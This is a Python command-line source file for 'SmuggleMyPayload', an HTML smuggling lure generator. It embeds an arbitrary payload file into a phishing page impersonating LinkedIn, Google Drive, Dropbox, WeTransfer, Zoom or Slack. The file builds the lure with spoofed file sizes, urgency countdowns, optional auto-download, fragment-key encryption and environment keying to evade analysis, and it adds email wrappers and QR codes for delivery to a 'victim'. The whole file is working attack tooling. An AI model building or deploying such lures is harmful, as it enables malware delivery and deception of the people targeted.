#!/usr/bin/env python3
"""
SmuggleMyPayload
Developed by Maverick
"""

import os, sys, argparse

from smuggle_backend import (
    DEFAULT_LOGOS, LOGO_HEIGHT, encode_image,
    TEMPLATES, TEMPLATE_HTML, METHODS, DEFAULT_OUTPUT, STYLES,
    rand_var, b64_encode, split_b64, sanitize_filename,
    make_deadline, make_timestamp,
    _xor_encode, _split_csv_chunks, _adaptive_chunk_size,
    _generate_junk_ws, _generate_decoy_dom,
    make_smuggle_js, make_trigger_js, build_html,
    build_preview, generate_email_wrapper, generate_qr_code,
)


class C:
    R  = '\033[91m'
    G  = '\033[92m'
    Y  = '\033[93m'
    B  = '\033[94m'
    M  = '\033[95m'
    CN = '\033[96m'
    W  = '\033[97m'
    D  = '\033[90m'
    BD = '\033[1m'
    X  = '\033[0m'

def red(s):    return f"{C.R}{s}{C.X}"
def green(s):  return f"{C.G}{s}{C.X}"
def yellow(s): return f"{C.Y}{s}{C.X}"
def blue(s):   return f"{C.B}{s}{C.X}"
def cyan(s):   return f"{C.CN}{s}{C.X}"
def bold(s):   return f"{C.BD}{s}{C.X}"
def dim(s):    return f"{C.D}{s}{C.X}"


BANNER = f"""{C.R}
  ╔═╗┌┬┐┬ ┬┌─┐┌─┐┬  ┌─┐╔╦╗┬ ┬╔═╗┌─┐┬ ┬┬  ┌─┐┌─┐┌┬┐
  ╚═╗││││ ││ ┬│ ┬│  ├┤ ║║║└┬┘╠═╝├─┤└┬┘│  │ │├─┤ ││
  ╚═╝┴ ┴└─┘└─┘└─┘┴─┘└─┘╩ ╩ ┴ ╩  ┴ ┴ ┴ ┴─┘└─┘┴ ┴─┴┘
{C.D}  Developed by Maverick{C.X}
"""


def hr():
    print(f"  {C.D}{'─' * 52}{C.X}")


def ask(prompt, default=''):
    suffix = f" {C.D}[{default}]{C.X}" if default else ""
    val = input(f"  {C.CN}➜{C.X} {prompt}{suffix}: ").strip()
    return val if val else default


def choose(prompt, options):
    print(f"\n  {C.BD}{prompt}{C.X}\n")
    for key, desc in options.items():
        print(f"    {C.Y}[{key}]{C.X}  {desc}")
    while True:
        pick = input(f"\n  {C.CN}➜{C.X} Select: ").strip()
        if pick in options:
            return pick
        print(f"  {C.R}[!] Invalid choice. Try again.{C.X}")


def show_config(config):
    hr()
    print(f"  {C.BD}Build Configuration{C.X}\n")
    for label, value in config.items():
        if value:
            print(f"    {C.D}{label:<20}{C.X} {value}")
    hr()


def prompt_template_metadata(template):
    opts = {}
    if template == '6':
        print(f"\n  {C.BD}LinkedIn Template Details{C.X}\n")
        opts['sender_name'] = ask("Sender name", "Sarah Chen")
        opts['sender_title'] = ask("Sender title", "Senior Talent Acquisition · Northrop Grumman")
        first = opts['sender_name'].split()[0] if opts['sender_name'] else 'S'
        last = opts['sender_name'].split()[-1] if len(opts['sender_name'].split()) > 1 else ''
        default_init = (first[0] + last[0]).upper() if last else first[0].upper()
        opts['sender_initials'] = ask("Sender initials", default_init)
    elif template == '7':
        print(f"\n  {C.BD}Google Drive Template Details{C.X}\n")
        opts['sharer_name'] = ask("Sharer name", "David Park")
        opts['sharer_email'] = ask("Sharer email", "d.park@company.com")
    elif template == '8':
        print(f"\n  {C.BD}Dropbox Template Details{C.X}\n")
        opts['sharer_name'] = ask("Sharer name", "Jordan Miller")
        opts['sharer_email'] = ask("Sharer email", "j.miller@company.com")
    elif template == '9':
        print(f"\n  {C.BD}WeTransfer Template Details{C.X}\n")
        opts['sharer_name'] = ask("Sharer name", "Alex Thompson")
        opts['sharer_email'] = ask("Sharer email", "a.thompson@company.com")
    elif template == '10':
        print(f"\n  {C.BD}Zoom Template Details{C.X}\n")
        opts['meeting_topic'] = ask("Meeting topic", "Q4 Strategy Review")
        opts['meeting_duration'] = ask("Meeting duration", "47 min")
    elif template == '11':
        print(f"\n  {C.BD}Slack Template Details{C.X}\n")
        opts['sharer_name'] = ask("Sharer name", "Maya Singh")
        opts['channel_name'] = ask("Channel name", "#project-updates")
    return opts if opts else None


def parse_display_files(raw):
    if not raw:
        return None
    files = []
    for entry in raw.split(','):
        entry = entry.strip()
        if ':' in entry:
            name, size = entry.rsplit(':', 1)
            files.append({'name': name.strip(), 'size': size.strip()})
        else:
            files.append({'name': entry, 'size': ''})
    return files if files else None


def parse_env_keys(tz=None, lang=None, screen=None):
    env = {}
    if tz:
        env['timezone'] = tz
    if lang:
        env['language'] = lang
    if screen and '-' in screen:
        parts = screen.split('-')
        try:
            env['screen_min'] = int(parts[0])
            env['screen_max'] = int(parts[1])
        except ValueError:
            pass
    return env if env else None


def interactive_mode():
    print(BANNER)
    print(f"  {C.D}Type 'quit' or 'q' at any prompt to exit.{C.X}\n")

    payload_path = None
    payload_data = None
    payload_b64 = None
    download_name = None
    template = None
    method = None
    redirect_url = None
    output_path = None
    custom_opts = None
    logo_path = None
    template_meta = None

    dark_mode = None
    display_size = None
    display_files = None
    countdown = False
    fragment_key = None
    env_keys = None

    while True:
        print(f"\n  {C.BD}Main Menu{C.X}\n")
        print(f"    {C.Y}[1]{C.X}  Set payload file")
        print(f"    {C.Y}[2]{C.X}  Set download filename")
        print(f"    {C.Y}[3]{C.X}  Select lure template")
        print(f"    {C.Y}[4]{C.X}  Select delivery method")
        print(f"    {C.Y}[5]{C.X}  Set redirect URL")
        print(f"    {C.Y}[6]{C.X}  Set output filename")
        print(f"    {C.Y}[7]{C.X}  Set brand logo image")
        print(f"    {C.M}[8]{C.X}  {C.M}Advanced options{C.X}")
        print(f"    {C.Y}[9]{C.X}  View current config")
        print(f"    {C.G}[B]{C.X}  {C.G}Build lure{C.X}")
        print(f"    {C.B}[P]{C.X}  {C.B}Preview mode (no payload){C.X}")
        print(f"    {C.B}[E]{C.X}  {C.B}Generate email wrapper{C.X}")
        print(f"    {C.B}[Q]{C.X}  {C.B}Generate QR code{C.X}")
        print(f"    {C.R}[0]{C.X}  Exit")

        pick = input(f"\n  {C.CN}➜{C.X} Select: ").strip().lower()

        if pick in ('0', 'q', 'quit', 'exit'):
            print(f"\n  {C.D}Exiting.{C.X}\n")
            sys.exit(0)

        elif pick == '1':
            hr()
            print(f"  {C.BD}Step 1: Payload File{C.X}\n")
            path = ask("Path to payload file")
            if path.lower() in ('q', 'quit'):
                continue
            if not path or not os.path.isfile(path):
                print(f"  {C.R}[!] File not found: {path}{C.X}")
                continue
            payload_path = path
            with open(payload_path, 'rb') as f:
                payload_data = f.read()
            payload_b64 = b64_encode(payload_data)
            ps = len(payload_data)
            bs = len(payload_b64)
            print(f"  {C.G}[+]{C.X} Loaded: {bold(payload_path)}")
            print(f"  {C.D}    {ps:,} bytes → {bs:,} base64 chars{C.X}")
            if ps > 2 * 1024 * 1024:
                print(f"  {C.Y}[!] Large payload (>2MB). HTML output will be very large.{C.X}")
            if not download_name:
                download_name = os.path.basename(payload_path)
                print(f"  {C.D}    Download filename auto-set: {download_name}{C.X}")

        elif pick == '2':
            hr()
            print(f"  {C.BD}Step 2: Download Filename{C.X}\n")
            default = download_name or (os.path.basename(payload_path) if payload_path else '')
            name = ask("Filename shown to victim", default)
            if name.lower() in ('q', 'quit'):
                continue
            download_name = name
            print(f"  {C.G}[+]{C.X} Download filename: {bold(download_name)}")

        elif pick == '3':
            hr()
            print(f"  {C.BD}Step 3: Lure Template{C.X}")
            template = choose("Available templates:", TEMPLATES)
            print(f"  {C.G}[+]{C.X} Template: {bold(TEMPLATES[template])}")
            custom_opts = None
            template_meta = None
            if template == '12':
                print(f"\n  {C.BD}Custom Template Settings{C.X}\n")
                custom_opts = {
                    'title': ask("Page title", "Secure Download"),
                    'heading': ask("Heading", "Your file is ready"),
                    'body': ask("Body text", "Download the file below."),
                    'btn_text': ask("Button text", "Download"),
                    'logo_text': ask("Logo / Brand name", "Download Portal"),
                    'accent': ask("Accent color (hex)", "#0078d4"),
                }
                print(f"  {C.G}[+]{C.X} Custom options saved.")
            else:
                template_meta = prompt_template_metadata(template)
                if template_meta:
                    print(f"  {C.G}[+]{C.X} Template metadata saved.")

        elif pick == '4':
            hr()
            print(f"  {C.BD}Step 4: Delivery Method{C.X}")
            method = choose("Available methods:", METHODS)
            print(f"  {C.G}[+]{C.X} Method: {bold(METHODS[method])}")

        elif pick == '5':
            hr()
            print(f"  {C.BD}Step 5: Redirect URL{C.X}\n")
            url = ask("URL to redirect after download (blank to disable)")
            if url.lower() in ('q', 'quit'):
                continue
            redirect_url = url if url else None
            if redirect_url:
                print(f"  {C.G}[+]{C.X} Redirect: {bold(redirect_url)}")
            else:
                print(f"  {C.D}[*] No redirect set.{C.X}")

        elif pick == '6':
            hr()
            print(f"  {C.BD}Step 6: Output Filename{C.X}\n")
            default_out = DEFAULT_OUTPUT.get(template or '1', 'lure.html')
            out = ask("Output HTML filename", default_out)
            if out.lower() in ('q', 'quit'):
                continue
            output_path = out
            print(f"  {C.G}[+]{C.X} Output: {bold(output_path)}")

        elif pick == '7':
            hr()
            print(f"  {C.BD}Step 7: Brand Logo Image{C.X}\n")
            print(f"  {C.D}Supply a real brand logo (png/jpg/svg) for realistic lures.{C.X}")
            print(f"  {C.D}Leave blank to use the default inline SVG.{C.X}\n")
            path = ask("Path to logo image (blank to clear)")
            if path.lower() in ('q', 'quit'):
                continue
            if path and not os.path.isfile(path):
                print(f"  {C.R}[!] File not found: {path}{C.X}")
                continue
            logo_path = path if path else None
            if logo_path:
                print(f"  {C.G}[+]{C.X} Logo: {bold(logo_path)}")
            else:
                print(f"  {C.D}[*] Using default SVG logo.{C.X}")

        elif pick == '8':
            hr()
            print(f"  {C.M}{C.BD}Advanced Options{C.X}\n")
            print(f"    {C.Y}[1]{C.X}  Dark mode        {C.D}({dark_mode or 'off'}){C.X}")
            print(f"    {C.Y}[2]{C.X}  Display file size {C.D}({display_size or 'off'}){C.X}")
            print(f"    {C.Y}[3]{C.X}  Extra files UI    {C.D}({len(display_files) if display_files else 0} files){C.X}")
            print(f"    {C.Y}[4]{C.X}  Countdown timer   {C.D}({'on' if countdown else 'off'}){C.X}")
            print(f"    {C.Y}[5]{C.X}  Fragment key      {C.D}({'set' if fragment_key else 'off'}){C.X}")
            print(f"    {C.Y}[6]{C.X}  Environment keying{C.D} ({'set' if env_keys else 'off'}){C.X}")
            print(f"    {C.Y}[0]{C.X}  Back to main menu")

            adv = input(f"\n  {C.CN}➜{C.X} Select: ").strip()

            if adv == '1':
                dm = choose("Dark mode:", {
                    '0': 'Off',
                    '1': 'Auto (prefers-color-scheme)',
                    '2': 'Force dark',
                })
                dark_mode = {'0': None, '1': 'auto', '2': 'force'}.get(dm)
                print(f"  {C.G}[+]{C.X} Dark mode: {bold(dark_mode or 'off')}")

            elif adv == '2':
                ds = ask("Display file size (e.g. 2.4 MB, blank to clear)")
                display_size = ds if ds else None
                print(f"  {C.G}[+]{C.X} Display size: {bold(display_size or 'off')}")

            elif adv == '3':
                raw = ask("Extra files (name:size,name:size or blank to clear)")
                display_files = parse_display_files(raw)
                ct = len(display_files) if display_files else 0
                print(f"  {C.G}[+]{C.X} Extra files: {bold(str(ct))}")

            elif adv == '4':
                countdown = not countdown
                print(f"  {C.G}[+]{C.X} Countdown: {bold('on' if countdown else 'off')}")

            elif adv == '5':
                fk = ask("URL fragment key (e.g. abc123, blank to clear)")
                fragment_key = fk if fk else None
                if fragment_key:
                    print(f"  {C.G}[+]{C.X} Fragment key set. Lure URL must include #{fragment_key}")
                else:
                    print(f"  {C.D}[*] Fragment key cleared.{C.X}")

            elif adv == '6':
                print(f"\n  {C.BD}Environment Keying{C.X}\n")
                tz = ask("Target timezone (e.g. America/New_York, blank to skip)")
                lang = ask("Target language prefix (e.g. en, ko, blank to skip)")
                scr = ask("Screen width range (e.g. 1200-1920, blank to skip)")
                env_keys = parse_env_keys(tz or None, lang or None, scr or None)
                if env_keys:
                    print(f"  {C.G}[+]{C.X} Env keying: {env_keys}")
                else:
                    print(f"  {C.D}[*] No environment keys set.{C.X}")

        elif pick == '9':
            show_config({
                'Payload': payload_path or dim('(not set)'),
                'Payload size': f"{len(payload_data):,} bytes" if payload_data else dim('(not set)'),
                'Download name': download_name or dim('(not set)'),
                'Template': TEMPLATES.get(template, dim('(not set)')),
                'Method': METHODS.get(method, dim('(not set)')),
                'Redirect': redirect_url or dim('(none)'),
                'Logo': logo_path or dim('(default SVG)'),
                'Output': output_path or dim('(auto)'),
                'Dark mode': dark_mode or dim('off'),
                'Display size': display_size or dim('off'),
                'Extra files': f"{len(display_files)} files" if display_files else dim('none'),
                'Countdown': 'on' if countdown else dim('off'),
                'Fragment key': fragment_key or dim('off'),
                'Env keying': str(env_keys) if env_keys else dim('off'),
            })

        elif pick == 'b':
            missing = []
            if not payload_b64:
                missing.append('Payload file (option 1)')
            if not template:
                missing.append('Lure template (option 3)')
            if missing:
                print(f"\n  {C.R}[!] Missing required settings:{C.X}")
                for m in missing:
                    print(f"      {C.R}•{C.X} {m}")
                continue

            if not download_name:
                download_name = os.path.basename(payload_path)
            if not method:
                method = '1'
            if not output_path:
                output_path = DEFAULT_OUTPUT.get(template, 'lure.html')

            build_opts = custom_opts
            if template_meta and template != '12':
                style = dict(STYLES.get(template, {}))
                style.update(template_meta)
                STYLES[template] = style

            show_config({
                'Payload': payload_path,
                'Download name': download_name,
                'Template': TEMPLATES[template],
                'Method': METHODS[method],
                'Redirect': redirect_url or '(none)',
                'Logo': logo_path or '(default SVG)',
                'Output': output_path,
            })

            print(f"\n  {C.BD}Building lure...{C.X}")
            html = build_html(template, payload_b64, download_name, method,
                              redirect_url, build_opts, logo_path,
                              dark_mode=dark_mode, display_size=display_size,
                              display_files=display_files, countdown=countdown,
                              fragment_key=fragment_key, env_keys=env_keys)

            with open(output_path, 'w') as f:
                f.write(html)

            print(f"\n  {C.G}[+] Lure page saved: {bold(output_path)}{C.X}")
            print(f"  {C.D}    HTML size: {len(html):,} bytes{C.X}")
            if fragment_key:
                print(f"  {C.Y}[!] Distribute URL with fragment: yoururl.com/page#{fragment_key}{C.X}")
            if env_keys:
                print(f"  {C.D}    Env keying active: {env_keys}{C.X}")
            print()

            again = ask("Build another? (y/n)", "n")
            if again.lower() != 'y':
                print(f"\n  {C.D}Done.{C.X}\n")
                break

        elif pick == 'p':
            if not template:
                print(f"  {C.R}[!] Select a template first (option 3).{C.X}")
                continue
            fn = download_name or 'document.pdf'
            prev_out = 'preview_' + DEFAULT_OUTPUT.get(template, 'preview.html')

            if template_meta and template != '12':
                style = dict(STYLES.get(template, {}))
                style.update(template_meta)
                STYLES[template] = style

            print(f"\n  {C.BD}Building preview...{C.X}")
            html = build_preview(template, fn, custom_opts=custom_opts,
                                 dark_mode=dark_mode, display_size=display_size,
                                 display_files=display_files, countdown=countdown)
            with open(prev_out, 'w') as f:
                f.write(html)
            print(f"  {C.G}[+] Preview saved: {bold(prev_out)}{C.X}")
            print(f"  {C.D}    Open in browser to review layout (dummy payload).{C.X}")

        elif pick == 'e':
            print(f"\n  {C.BD}Email Wrapper Generator{C.X}\n")
            lure_url = ask("Full URL where lure will be hosted")
            if not lure_url:
                print(f"  {C.R}[!] URL required.{C.X}")
                continue
            t = template or '1'
            fn = download_name or 'document.pdf'
            email_html = generate_email_wrapper(lure_url, t, filename=fn)
            email_out = 'email_wrapper.html'
            with open(email_out, 'w') as f:
                f.write(email_html)
            print(f"  {C.G}[+] Email wrapper saved: {bold(email_out)}{C.X}")
            print(f"  {C.D}    No JS, inline CSS, email-safe HTML.{C.X}")

        elif pick == 'qr':
            print(f"\n  {C.BD}QR Code Generator{C.X}\n")
            url = ask("URL to encode in QR code")
            if not url:
                print(f"  {C.R}[!] URL required.{C.X}")
                continue
            qr_out = ask("Output filename", "qr.png")
            result = generate_qr_code(url, qr_out)
            print(f"  {C.G}[+] QR code saved: {bold(result)}{C.X}")

        else:
            print(f"  {C.R}[!] Invalid option.{C.X}")


def main():
    parser = argparse.ArgumentParser(
        description='SmuggleMyPayload — HTML Smuggling Lure Generator',
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument('-p', '--payload', help='Path to payload file')
    parser.add_argument('-n', '--name', help='Download filename shown to victim')
    parser.add_argument('-t', '--template', choices=TEMPLATES.keys(),
                        help='Template (1-12)')
    parser.add_argument('-m', '--method', choices=METHODS.keys(),
                        default='1', help='Delivery method (1=click, 2=auto)')
    parser.add_argument('-r', '--redirect', help='Redirect URL after download')
    parser.add_argument('-o', '--output', help='Output HTML filename')
    parser.add_argument('--title', help='Custom template: page title')
    parser.add_argument('--heading', help='Custom template: heading text')
    parser.add_argument('--body-text', help='Custom template: body text')
    parser.add_argument('--btn-text', help='Custom template: button text')
    parser.add_argument('--logo-text', help='Custom template: logo/brand name')
    parser.add_argument('--accent', help='Custom template: accent color hex')
    parser.add_argument('--logo', help='Path to brand logo image (png/jpg/svg)')

    parser.add_argument('--dark', choices=['auto', 'force'],
                        help='Dark mode (auto=prefers-color-scheme, force=always)')
    parser.add_argument('--display-size', help='Spoofed file size shown in UI (e.g. "2.4 MB")')
    parser.add_argument('--display-files',
                        help='Extra file list UI: "name:size,name:size"')
    parser.add_argument('--countdown', action='store_true',
                        help='Enable live countdown timer on deadline text')
    parser.add_argument('--fragment-key',
                        help='URL fragment key for payload encryption at rest')
    parser.add_argument('--env-tz', help='Environment keying: target timezone')
    parser.add_argument('--env-lang', help='Environment keying: target language prefix')
    parser.add_argument('--env-screen',
                        help='Environment keying: screen width range (e.g. 1200-1920)')

    parser.add_argument('--preview', action='store_true',
                        help='Preview mode: build with dummy payload')
    parser.add_argument('--email-wrapper',
                        help='Generate email-safe HTML wrapper for given lure URL')
    parser.add_argument('--qr', help='Generate QR code for given URL')

    args = parser.parse_args()

    if args.email_wrapper:
        t = args.template or '1'
        fn = args.name or 'document.pdf'
        email_html = generate_email_wrapper(args.email_wrapper, t, filename=fn)
        out = args.output or 'email_wrapper.html'
        with open(out, 'w') as f:
            f.write(email_html)
        print(f"{green('[+]')} Email wrapper saved: {bold(out)} ({len(email_html):,} bytes)")
        return

    if args.qr:
        out = args.output or 'qr.png'
        result = generate_qr_code(args.qr, out)
        print(f"{green('[+]')} QR code saved: {bold(result)}")
        return

    if not args.payload and not args.preview:
        interactive_mode()
        return

    template = args.template or '1'
    download_name = args.name or (os.path.basename(args.payload) if args.payload else 'document.pdf')
    method = args.method or '1'
    redirect_url = args.redirect
    output_path = args.output or DEFAULT_OUTPUT.get(template, 'lure.html')

    custom_opts = None
    if template == '12':
        custom_opts = {
            'title': args.title or 'Secure Download',
            'heading': args.heading or 'Your file is ready',
            'body': getattr(args, 'body_text', None) or 'Download the file below.',
            'btn_text': args.btn_text or 'Download',
            'logo_text': args.logo_text or 'Download Portal',
            'accent': args.accent or '#0078d4',
        }

    logo_path = args.logo
    if logo_path and not os.path.isfile(logo_path):
        print(yellow(f"[!] Logo file not found: {logo_path} — using default SVG"))
        logo_path = None

    dark_mode = args.dark
    display_size = args.display_size
    display_files = parse_display_files(args.display_files)
    countdown_flag = args.countdown
    fragment_key = args.fragment_key
    env_keys = parse_env_keys(args.env_tz, args.env_lang, args.env_screen)

    if args.preview:
        html = build_preview(template, download_name, custom_opts=custom_opts,
                             logo_path=logo_path, dark_mode=dark_mode,
                             display_size=display_size, display_files=display_files,
                             countdown=countdown_flag)
        with open(output_path, 'w') as f:
            f.write(html)
        print(f"{green('[+]')} Preview saved: {bold(output_path)} ({len(html):,} bytes)")
        return

    if not os.path.isfile(args.payload):
        print(red(f"[!] File not found: {args.payload}"))
        sys.exit(1)

    with open(args.payload, 'rb') as f:
        payload_data = f.read()
    payload_b64 = b64_encode(payload_data)

    html = build_html(template, payload_b64, download_name, method,
                      redirect_url, custom_opts, logo_path,
                      dark_mode=dark_mode, display_size=display_size,
                      display_files=display_files, countdown=countdown_flag,
                      fragment_key=fragment_key, env_keys=env_keys)

    with open(output_path, 'w') as f:
        f.write(html)

    print(f"{green('[+]')} Lure page saved: {bold(output_path)} ({len(html):,} bytes)")
    print(f"    Template: {TEMPLATES[template]} | Method: {METHODS[method]}")
    print(f"    Filename: {download_name}")
    if logo_path:
        print(f"    Logo:     {logo_path}")
    if redirect_url:
        print(f"    Redirect: {redirect_url}")
    if dark_mode:
        print(f"    Dark:     {dark_mode}")
    if fragment_key:
        print(f"    Fragment: #{fragment_key}")
    if env_keys:
        print(f"    Env keys: {env_keys}")


if __name__ == '__main__':
    main()
